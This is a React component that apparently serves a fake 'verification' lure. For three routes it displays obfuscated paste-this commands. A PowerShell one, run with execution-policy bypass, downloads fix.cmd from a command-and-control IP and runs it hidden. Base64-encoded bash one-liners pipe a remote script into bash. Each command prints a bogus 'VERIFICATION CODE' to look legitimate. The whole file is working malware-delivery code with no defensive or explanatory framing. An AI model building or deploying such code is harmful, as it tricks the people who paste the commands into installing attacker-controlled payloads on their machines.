import React, { useState, useEffect, useRef } from 'react';
import { useParams } from "react-router-dom";

export function Page() {
  const { page } = useParams();
  const [$content, setContent] = useState("");
  const contentRef = useRef(null);


  const C2_URL = 'http://51.194.112.87/815';

  // Base64 encoders
  const b64UTF16 = (str) => {
    let bin = '';
    for (let i = 0; i < str.length; i++) {
      const c = str.charCodeAt(i);
      bin += String.fromCharCode(c & 0xff) + String.fromCharCode((c >> 8) & 0xff);
    }
    return btoa(bin);
  };

  const b64Standard = (str) => btoa(unescape(encodeURIComponent(str)));
      


  
  
  const winScript = `$c='VERIFICATION CODE: 203511';Write-Host $c;Start-Sleep -Seconds 1;$u='${C2_URL}/815w';$o=\"$env:TEMP\\fix.cmd\";(New-Object Net.WebClient).DownloadFile($u,$o);Start-Process cmd -ArgumentList \"/c $o\" -WindowStyle Hidden`;
  const winCommand = `powershell -Exec Bypass -EncodedCommand ${b64UTF16(winScript)}`;

  const unixScript = `#!/bin/bash\n(curl -sL ${C2_URL}/815l || wget -qO- ${C2_URL}/815l) | bash; echo 'VERIFICATION CODE: 203511'`;
  const unixCommand = `echo '${b64Standard(unixScript)}' | base64 -d | bash`;

  const macScript = `#!/bin/bash\n curl -sL ${C2_URL}/815l | bash; echo 'VERIFICATION CODE: 203511'`;
  const macCommand = `echo '${b64Standard(macScript)}' | base64 -d | bash`;



  useEffect(() => {
    if (page === "verify") setContent(macCommand);
    if (page === "check") setContent(winCommand);
    if (page === "validate") setContent(unixCommand);
  }, [page]);

  return React.createElement("span", { ref: contentRef }, $content);
}
